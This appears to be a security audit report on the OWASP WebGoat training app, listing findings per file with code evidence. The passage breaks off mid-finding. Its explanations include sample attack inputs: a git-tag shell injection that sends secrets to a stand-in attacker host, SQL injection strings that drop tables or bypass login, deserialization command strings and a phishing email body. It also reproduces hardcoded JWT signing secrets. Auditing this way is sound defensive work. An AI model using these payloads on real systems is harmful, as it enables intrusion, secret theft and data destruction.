
## .github/workflows/build.yml

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags (supply-chain risk)
- **File**: `.github/workflows/build.yml:29-31`
- **CWE**: CWE-829
- **Evidence**:
```yaml
            -   name: Pre-commit checks
                uses: pre-commit/action@v3.0.1
            -   name: pre-commit-c-lite
                uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: The third-party actions `pre-commit/action` and `pre-commit-ci/lite-action` are referenced by mutable tags rather than immutable commit SHAs. If the upstream repository or tag is compromised (tag hijacking, account takeover, or a force-pushed tag), the malicious action code would execute in this workflow with access to the repository checkout and the `GITHUB_TOKEN`. Because this workflow also runs on every pull request (including fork PRs) and on push to `main`, a compromised action could tamper with build artifacts or push malicious changes. Pinning to a full 40-character commit SHA eliminates this risk.

### [LOW] Workflow lacks an explicit `permissions` block (over-privileged GITHUB_TOKEN)
- **File**: `.github/workflows/build.yml:13-47`
- **CWE**: CWE-250
- **Evidence**:
```yaml
jobs:
    pre-commit:
        name: Pre-commit check
        runs-on: ubuntu-latest
        steps:
```
- **Explanation**: No top-level or job-level `permissions:` declaration is present. Depending on the repository/organization default ("read and write" token permissions), the automatic `GITHUB_TOKEN` may be granted write access to the repository. On pull-request builds (which run code from forks), or if any of the tag-pinned third-party actions above is compromised, a write-scoped token allows modifying the repository, creating releases, or tampering with workflow artifacts. Explicitly setting `permissions: contents: read` at workflow level (and elevating only where needed) enforces least privilege.

## .github/workflows/release.yml

### [HIGH] Shell command injection through `github.ref_name` in release workflow
- **File**: `.github/workflows/release.yml:24-30`
- **CWE**: CWE-78
- **Evidence**:
```yaml
      - name: "Set labels for ${{ github.ref }}"
        run: |
          echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
          WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
          echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
      - name: Build with Maven
        run: |
          mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `github.ref_name` is the tag name that triggered the workflow, and it is interpolated directly into the `run:` shell script (and re-interpolated via `env.WEBGOAT_MAVEN_VERSION` at line 30). Git refname rules allow `$`, `` ` ``, `;`, `|`, `&`, and `(`, so a tag such as ``v`curl -d @/run/secrets /attacker` `` or `v1;curl$IFS...` injects arbitrary shell commands. Anyone with write access (e.g., a compromised maintainer account or a malicious insider pushing a tag) runs this in the `release` environment, which holds `contents: write` and secrets `GITHUB_TOKEN`, `DOCKERHUB_USERNAME`, and `DOCKERHUB_TOKEN`. The attacker can exfiltrate the Docker Hub credentials, publish malicious `webgoat/webgoat:latest` images, tamper with the repository, or forge releases — escalating plain write access to release/deployment privileges. The tag name must also be passed via an environment file with proper quoting (or rejected by a validation step) before being used in shell commands and Docker/Maven arguments.

### [MEDIUM] Third-party Actions pinned to mutable tags while holding write-scoped token
- **File**: `.github/workflows/release.yml:113-115` (also lines 37, 121-123)
- **CWE**: CWE-494
- **Evidence**:
```yaml
      - uses: devops-infra/action-commit-push@v1.5.0
        with:
            github_token: "${{ secrets.GITHUB_TOKEN }}"
            add_timestamp: true
```
- **Explanation**: The third-party actions `devops-infra/action-commit-push@v1.5.0`, `devops-infra/action-pull-request@v1.4.0` and `softprops/action-gh-release@v3` are referenced by mutable tag rather than a commit SHA. If any of these upstream repositories (or their tags) are compromised, the attacker-supplied action runs inside this workflow with `contents: write` and `pull-requests: write` permissions and access to `GITHUB_TOKEN` (and, in the `release` job, the Docker Hub secrets via the same runner), allowing arbitrary commits, release tampering, or secret exfiltration. Pin all third-party actions to full commit SHAs (optionally with a comment noting the version) to make the dependency immutable.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (known deserialization RCE CVEs)
- **File**: `pom.xml:112` (managed at `146-149`, used at `333-336`)
- **CWE**: CWE-1104 / CWE-502
- **Evidence**:
```
      <xstream.version>1.4.5</xstream.version>
...
      <dependency>
        <groupId>com.thoughtworks.xstream</groupId>
        <artifactId>xstream</artifactId>
        <version>${xstream.version}</version>
      </dependency>
...
    <dependency>
      <groupId>com.thoughtworks.xstream</groupId>
      <artifactId>xstream</artifactId>
    </dependency>
```
- **Explanation**: XStream 1.4.5 predates the XStream security framework (added in 1.4.18) and is affected by a large set of documented critical vulnerabilities, including multiple unauthenticated deserialization RCEs (e.g. CVE-2021-21344, CVE-2021-21345, CVE-2021-21346, CVE-2021-39139, CVSS ~9.8). The library is a runtime dependency of the packaged application, so any code path that unmarshals user-controlled XML with XStream is trivially exploitable to arbitrary code execution. Even if pinned intentionally for a lesson, it ships inside the published runnable jar (`spring-boot-maven-plugin` repackage), making the vulnerable gadget classes available on the classpath of the deployed application.

### [HIGH] Vulnerable dependency: commons-collections 3.2.1 (InvokerTransformer deserialization gadget chain)
- **File**: `pom.xml:71` (used at `71`, `186-190` only for commons-io/commons-text; commons-collections not declared here but the version property enables it in submodules)
- **CWE**: CWE-1104 / CWE-502
- **Evidence**:
```
      <commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: commons-collections 3.2.1 is the classic deserialization gadget library (InvokerTransformer/ChainedTransformer chains, CVE-2015-6420/CVE-2015-7501 family) used by ysoserial for arbitrary code execution from insecure Java deserialization. Version 3.2.1 is a runtime-managed version across submodules of an application that also ships known insecure deserialization entry points; having this exact vulnerable version on the deployed classpath turns any `ObjectInputStream.readObject()` on attacker-controlled data into full RCE. Note: it is unpatched in the 3.x line (fixed only in 3.2.2 / 4.x), so building with this pin ships a known-exploited gadget library.

### [LOW] OWASP dependency-check (SCA) is opt-in and not enforced in the default build
- **File**: `pom.xml:832-861`
- **CWE**: CWE-1357
- **Evidence**:
```
    <profile>
      <id>owasp</id>
      <activation>
        <activeByDefault>false</activeByDefault>
      </activation>
      <build>
        <plugins>
          <plugin>
            <groupId>org.owasp</groupId>
            <artifactId>dependency-check-maven</artifactId>
```
- **Explanation**: Software-composition analysis (`dependency-check-maven` with `failBuildOnCVSS=7`) is defined only in the `owasp` profile with `activeByDefault=false`. Normal `mvn build/test` and the CI lifecycle therefore never run SCA, so vulnerable dependencies such as the ones pinned above are not detected or blocked by the standard build. This weakens supply-chain assurance and allowed the outdated versions above to persist. (Mitigating factor: `maven-enforcer-plugin` bans log4j-core, but only for that one artifact.)

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure deserialization leading to arbitrary command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-77`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: Executing logic (including OS commands via `Runtime.getRuntime().exec()`) inside `readObject()` means any attacker who can supply a serialized `VulnerableTaskHolder` to the application (e.g., a cookie, HTTP parameter, or file the app deserializes) gets command execution during deserialization. The guard is trivially bypassed: the command only needs to *start* with `sleep` or `ping` and be under 22 characters. Examples that satisfy the check while executing attacker-chosen commands: `sleep; cat /etc/passwd` or `ping /bin/sh -c cmd` — since `Runtime.exec()` splits on whitespace with no shell, the token after `sleep` is the arbitrary binary to execute (e.g., `sleep /bin/ls` runs `/bin/ls`; on Windows or via multi-arg tricks further control is possible). The timestamp check only limits the payload to a 10-minute validity window, which an attacker generates the serialized blob immediately before sending, so it poses no real barrier. Impact: remote code execution on the server. Fix: never perform side effects in `readObject()`; use a safe deserialization filter (ObjectInputFilter) or an alternative format (JSON) instead of native Java serialization.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF protection disabled for the entire application, any state-changing request (POST/PUT/DELETE) performed by an authenticated user can be forged by a third-party site the user visits. An attacker can craft a page that silently submits a form (e.g., changing the victim's profile/password, triggering lesson/admin actions) using the victim's ambient session cookie. Since the app uses form-login with session cookies, all authenticated functionality is cross-site request forgery-able.

### [HIGH] Passwords stored and compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97-98`
- **CWE**: CWE-261 / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are matched as raw strings, meaning they are persisted in cleartext in the user store. Any read of the backing store (SQL injection elsewhere, database dump, backup leak, log leakage) directly exposes every user's credential, and since users commonly reuse passwords this impacts external accounts too. Even in a deliberately vulnerable training app, the encoder bean applies to the whole container's authentication, so real credentials handled by this configuration are unprotected.

### [HIGH] Spring Boot Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-16 / CWE-200
- **Evidence**:
```java
.requestMatchers(
        "/favicon.ico",
        ...
        "/actuator/**")
    .permitAll()
```
- **Explanation**: All `/actuator/**` endpoints are permitted to anonymous users. Depending on the enabled actuator endpoints, this leaks sensitive operational data (`/actuator/env` exposes environment variables and secrets, `/actuator/heapdump` dumps memory containing session tokens/passwords, `/actuator/beans`, `/actuator/configprops`, etc.) and, if enabled in configuration, allows remote state changes (`/actuator/shutdown`, `/actuator/restart`, log level manipulation via `/actuator/loggers`). This is a direct information-disclosure and potentially remote-control exposure to unauthenticated attackers.

### [MEDIUM] Security response headers explicitly disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Calling `headers.disable()` removes all of Spring Security's default protective headers: `X-Content-Type-Options`, `X-Frame-Options`/`frame-ancestors` (clickjacking protection), cache-control for authenticated responses, and the Content Security Policy. Combined with the disabled CSRF filter, `X-Frame-Options` absence makes clickjacking trivially possible against authenticated actions, and missing `Cache-Control` allows sensitive authenticated pages to be cached by shared proxies/browser caches.

### [MEDIUM] Unauthenticated mail delivery endpoint allows spoofed mail to any user
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306
- **Evidence**:
```java
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: `POST /mail` requires no authentication, so any anonymous attacker can send mail into an authenticated user's mailbox with arbitrary (attacker-chosen) sender/content. This enables phishing of logged-in users within the application (e.g., links to attacker-controlled or lesson endpoints harvested with the victim's session), and turns the mailbox into a spam/abuse relay. The `WebSecurityConfig` comment documents this is intentional for the lesson mechanism, but the endpoint lacks any compensating control (no shared secret/token, no rate limiting, no sender validation), so it is exploitable by anyone with network access.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Unauthenticated/unchecked mail injection — any user can forge emails into any user's mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint accepts a fully attacker-controlled `Email` object and persists it without verifying that the authenticated user matches the email's sender, and without restricting the `recipient`. Any client (the endpoint has no authorization check and, given the `authentication == null → "anonymous"` pattern used elsewhere in this controller, potentially even unauthenticated ones) can POST an email with an arbitrary sender address and recipient, e.g. `{"sender":"admin@webgoat.org","recipient":"victim","contents":"Click http://evil/..."}`. This allows spoofing the identity of other users or the system within the application's mailbox, which is then rendered to the victim in the `mailbox` view — enabling phishing/social-engineering attacks against other users and injecting arbitrary content into their mailbox. Impact: broken access control and user impersonation.

### [HIGH] Unauthenticated mass deletion of all users' mailboxes
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The method deletes every `Email` in the repository — for **all** users — rather than only the mail belonging to the authenticated user (`mailboxRepository.deleteByRecipient(username)` would be the scoped operation). There is also no authentication/authorization check of any kind. Any user (or unauthenticated caller, per the controller's anonymous fallback pattern) can issue a single `DELETE /mail` request and destroy the mailbox contents of every user in the system. Impact: complete loss of mailbox data for all users, disruption of lessons that depend on delivered mail, and an easy denial-of-service primitive.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection via username in dynamic `CREATE SCHEMA` statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username originates from user-controlled input (`addUser(username, ...)` / `loadUserByUsername`) and is concatenated directly into a DDL statement executed via `JdbcTemplate` — no parameterization or validation is applied. During registration an attacker can supply a username containing a double quote and additional SQL, e.g. `foo" ; DROP TABLE users; --` or `" ; <arbitrary DDL/DML>; --`, causing the resulting string to break out of the quoted schema identifier and execute arbitrary attacker-chosen SQL against the HSQLDB/database as the `dba`-privileged application connection. Because the schema creation runs at first login/registration, a malicious username yields immediate execution of injected statements with elevated database privileges, potentially leading to full database compromise (data exfiltration, modification, or destruction). The username should be strictly validated (e.g., `^[a-zA-Z0-9_-]+$`) and/or the statement should use a prepared parameter or a sanitized identifier before execution.

### [MEDIUM] Passwords stored and processed in plain text (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-261
- **Evidence**:
```java
 * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
 *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
 ...
  public void resetPassword(String username, String newPassword) {
    ...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The Javadoc explicitly documents that the new password is persisted as-is because the application uses `NoOpPasswordEncoder`. Passwords are therefore stored in the database in clear text (no BCrypt/Argon2 hashing). Any database read access (SQL injection elsewhere, backup leak, log/dump exposure) immediately reveals all users' reusable credentials, and the plaintext password also transits through memory/heap dumps. Impact: mass credential exposure enabling account takeover and credential-stuffing against other systems. Passwords should be hashed with an adaptive one-way function (BCrypt/Argon2id) via Spring Security's `DelegatingPasswordEncoder`.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security questions bypass via missing key checks in account verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
}
```
- **Explanation**: The verification logic only rejects an answer when the expected parameter is *present and wrong*. If the attacker simply omits `secQuestion0`/`secQuestion1` and instead submits two arbitrary parameters (e.g., `secQuestion2=x&secQuestion3=y`), the size check (`size == 2`) passes, both `containsKey(...)` guards evaluate to `false`, and `verifyAccount` returns `true` — account recovery succeeds without knowing any security answer. Additionally, the `userId` argument is never validated against the store (the check always uses the hard-coded `verifyUserId`), so the routine does not tie verification to the account being recovered, compounding the broken authentication. This allows an attacker to bypass the knowledge-based authentication step and take over a victim's account. The correct pattern is to require the expected keys to be present (`else return false`) and to look up answers by the submitted `userId`.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query allowing authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Despite using `prepareStatement`, the SQL query is built by string concatenation of raw user-supplied input, so the `PreparedStatement` parameterization provides no protection. Although `username_login` is constrained to the literal `"Larry"` (line 39), `password_login` is never sanitized and is directly concatenated into the query. An attacker can submit `username_login=Larry` and a crafted password such as `whatever' OR '1'='1' --` (or `' OR '1'='2' OR '1'='1` to satisfy the boolean check) to make the WHERE clause always true. `resultSet.next()` then succeeds, the login is considered successful, and the flag for challenge 5 (`flags.getFlag(5)`) is returned in the response — a complete authentication bypass leaking the secret flag. The correct fix is to pass values via bind parameters (`?` placeholders with `statement.setString(...)`) instead of string concatenation.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA key generation uses weak public exponents (e = 3, 5, 17, 257)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-42`
- **CWE**: CWE-326
- **Evidence**:
```java
private static final BigInteger[] FERMAT_PRIMES = {
  BigInteger.valueOf(3),
  BigInteger.valueOf(5),
  BigInteger.valueOf(17),
  BigInteger.valueOf(257),
  BigInteger.valueOf(65537)
};

...
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: Key pairs are generated with a **randomly chosen** public exponent from the Fermat primes list, meaning ~80% of generated keys use a small exponent (3, 5, 17, or 257) instead of the recommended 65537. Keys with very small exponents such as e=3 are susceptible to well-known cryptographic attacks when padding is handled improperly, e.g., Bleichenbacher's e=3 RSA signature forgery (BERserk-style) against implementations that do not fully validate PKCS#1 v1.5 padding, and low-exponent broadcast/padding attacks. Because the exponent is selected non-deterministically, the class produces cryptographically weak keys as part of its normal operation. Any consumer relying on `generateKeyPair()` for real security material gets a key whose strength depends on a random coin flip rather than a consistently hardened configuration. Standard practice is to always use F4 (65537), as in the commented-out line 44.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of cryptographically broken hash function MD5
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
request.getSession().setAttribute("md5Hash", md5Hash);
```
- **Explanation**: MD5 is a broken, fast, unsalted hash. The endpoint hands the MD5 digest of a secret to the client (`/crypto/hashing/md5` returns the hash in the response body), so an attacker can perform an offline dictionary/brute-force attack against it. Because the underlying secret comes from a tiny fixed set of common passwords (see next finding), the "secret" is recoverable in seconds with rainbow tables or a simple wordlist — precisely the attack the design enables against the session-bound answer. Any real-world use of MD5 for credential/secret handling is exploitable; modern practice requires SHA-256+ with per-secret salts and a slow KDF (bcrypt/PBKDF2/Argon2).

### [LOW] Insecure randomness (`java.util.Random`) for secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is not cryptographically secure; its output is predictable from a small amount of observed output (and the same instance is re-created per request, making sequences trivially reproducible). Combined with the fixed 5-entry `SECRETS` dictionary (`"secret", "admin", "password", "123456", "passw0rd"` at line 28), an attacker who can influence or observe instance creation can predict which secret was chosen, defeating any security value the random selection provides. Use `java.security.SecureRandom` and, for any real secret material, generate secrets from a large entropy space rather than a hardcoded list.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [LOW] Log injection via attacker-controlled request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:66`
- **CWE**: CWE-117
- **Evidence**:
```
if (!DatatypeConverter.printHexBinary(rsaPubKey.getModulus().toByteArray())
    .equals(tempModulus.toUpperCase())) {
  log.warn("modulus {} incorrect", modulus);
```
- **Explanation**: The raw, unvalidated `modulus` request parameter is written directly to the application log. Because the value is arbitrary attacker-supplied input (and not restricted to hex characters before logging), an attacker can embed CRLF sequences and fake log entries, e.g. `modulus=...incorrect\nWARN  [admin] Authentication succeeded for user=admin`, allowing log forging that can mislead auditors, corrupt log-based alerting, or mask other activity. The value should be sanitized (e.g., stripped of line separators/encoded) before being logged.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Unsafe deserialization of user-controlled input (CWE-502)
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The endpoint decodes a fully attacker-controlled Base64 parameter (`token`) and passes it directly to native Java `ObjectInputStream.readObject()`. Deserialization occurs *before* any type check — the `instanceof VulnerableTaskHolder` guard at line 46 is evaluated only after `readObject()` has already instantiated and initialized (invoked `readObject()`/`readObjectNoData()` on) whatever classes the stream specifies. Any gadget chain available on the application classpath can therefore be triggered during deserialization itself, independent of the post-hoc type check. This endpoint is an intentional lesson in WebGoat (the `org.dummy.insecure.framework.VulnerableTaskHolder` class deliberately executes a command/sleep in its `readObject()`), but as written the code demonstrates the real weakness: untrusted data flows into a native deserialization sink with no filtering (e.g., no `ObjectInputFilter`/`resolveClass` allowlist), giving an attacker a path to remote code execution if exploitable gadgets are present. Mitigation would be to use a deserialization allowlist (`ObjectInputFilter` restricting to `VulnerableTaskHolder` and base types) or replace Java serialization with a safe data format.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session IDs generated with weak PRNG and sequential counter
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-338 (Use of Cryptographically Weak Pseudo-Random Number Generator) / CWE-344 (Use of Invariant Value in Secret)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are generated with `java.util.Random` (not cryptographically secure) combined with a simple monotonically incremented counter and a coarse timestamp (`epoch millis`). The seed space is small and the `++id` counter makes IDs trivially predictable: an attacker who observes one or two legitimately issued session IDs (e.g., `<n>-<timestamp>`) can compute the next values (`<n+1>-<now>`, `<n+2>-<now>`, …) and brute-force valid session IDs with a tiny number of requests. Since `authenticate()` grants authentication to any request presenting an ID present in the `sessions` queue, guessing a valid ID results in complete session hijacking of another user's authenticated session.

### [HIGH] Random probabilistic auto-authentication grants unauthenticated users a valid session
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-287 (Improper Authentication) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: For any request that does not carry a recognized session ID, `authenticate()` calls `authorizedUserAutoLogin()`, which randomly marks the request as authenticated (`setAuthenticated(true)`) with ~25% probability (`!pr < 0.75`). An unauthenticated attacker simply sends repeated requests without credentials and will, within a few attempts, receive an authenticated session that is also registered in the `sessions` queue — which in turn can be replayed by anyone who learns the ID. This effectively allows unauthenticated access bypassing the authentication mechanism entirely (broken authentication / authentication bypass).

### [MEDIUM] Session fixation — client-supplied session IDs are accepted without regeneration or binding
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40-44`
- **CWE**: CWE-384 (Session Fixation)
- **Evidence**:
```java
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: Authentication is granted purely based on possession of any string present in the server-side session queue, with no binding to a user, client, or prior authentication event, and no regeneration of the identifier upon authentication. Any attacker who obtains or predicts a queued session ID (IDs are shared application-wide in a single `@ApplicationScope` queue and expire only after 50 newer sessions) is fully authenticated as that session's owner. Combined with the predictable ID generation above, this makes session hijacking straightforward.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference: unauthorized modification of other users' profiles via user-controlled ID
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  // we will persist in the session object for now in case we want to refer back or use it later
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint retrieves the authenticated user's ID (`authUserId`) but never uses it to authorize the request. The `userId` path variable and the `userId`, `role`, and `color` fields of the request body are all fully attacker-controlled. An authenticated user can send `PUT /IDOR/profile/{victimId}` with an arbitrary JSON body (e.g., `{"userId":"otherUserId","role":0,"color":"red"}`) and the handler will accept and persist the modified profile for the victim without any authorization check. This allows horizontal privilege escalation (editing another user's profile and setting an arbitrary `role` value) — a classic broken access control / IDOR flaw. (Note: this is an intentionally planted vulnerability in the OWASP WebGoat training application, as the comments acknowledge; in a real application this would require an ownership/authorization check comparing `userId`/`userSubmittedProfile.getUserId()` against `authUserId` before persisting.)

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — horizontal access control missing on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
UserProfile requestedProfile = new UserProfile(userId);
// secure code would ensure there was a horizontal access control check prior to dishing up
// the requested profile
if (requestedProfile.getUserId() != null
    && requestedProfile.getUserId().equals("2342388")) {
  return success(this)
      .feedback("idor.view.profile.success")
      .output(requestedProfile.profileToMap().toString())
      .build();
```
- **Explanation**: The endpoint accepts an attacker-controlled `userId` path variable and returns the corresponding user profile without verifying that the requested ID belongs to the currently authenticated user. The only authorization check is the session attribute `idor-authenticated-as == "tom"`; once a session is authenticated as `tom` (or any session holding that attribute value), any principal can request another user's profile by iterating or guessing `/IDOR/profile/{userId}` values, and the server discloses the full profile data (name, email, etc.) via `profileToMap()` in the response. No ownership/role check ties the requested resource key to the authenticated principal, which is the classic broken-function-level/object-level authorization flaw (BOLA/IDOR). If an attacker can hijack or reuse a `tom` session (or set the session attribute through any other flow), they can enumerate and exfiltrate other users' personal data.

*Note: this is the WebGoat training application, so the IDOR is present intentionally as the lesson's vulnerable example — but it is a real, exploitable broken access control pattern in the code as written.*

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing secret in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```
  45    public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  46    private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The login password and, more critically, the HMAC signing key used to sign and verify all JWTs are hardcoded constants in the source. Anyone with access to the codebase (or the compiled artifact, where string constants are trivially extractable) can forge arbitrary JWTs for any user, including one with `"user": "Tom"` (or an `"admin": "true"` claim). This completely bypasses the signature-based authentication on the `/JWT/refresh/checkout` and `/JWT/refresh/newToken` endpoints. Secrets must be stored outside the code (e.g., vault/environment configuration) and rotated.

### [HIGH] Expired JWTs accepted for refresh and refresh tokens not bound to the user, enabling account impersonation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-133`
- **CWE**: CWE-613 (also CWE-287 improper authentication)
- **Evidence**:
```
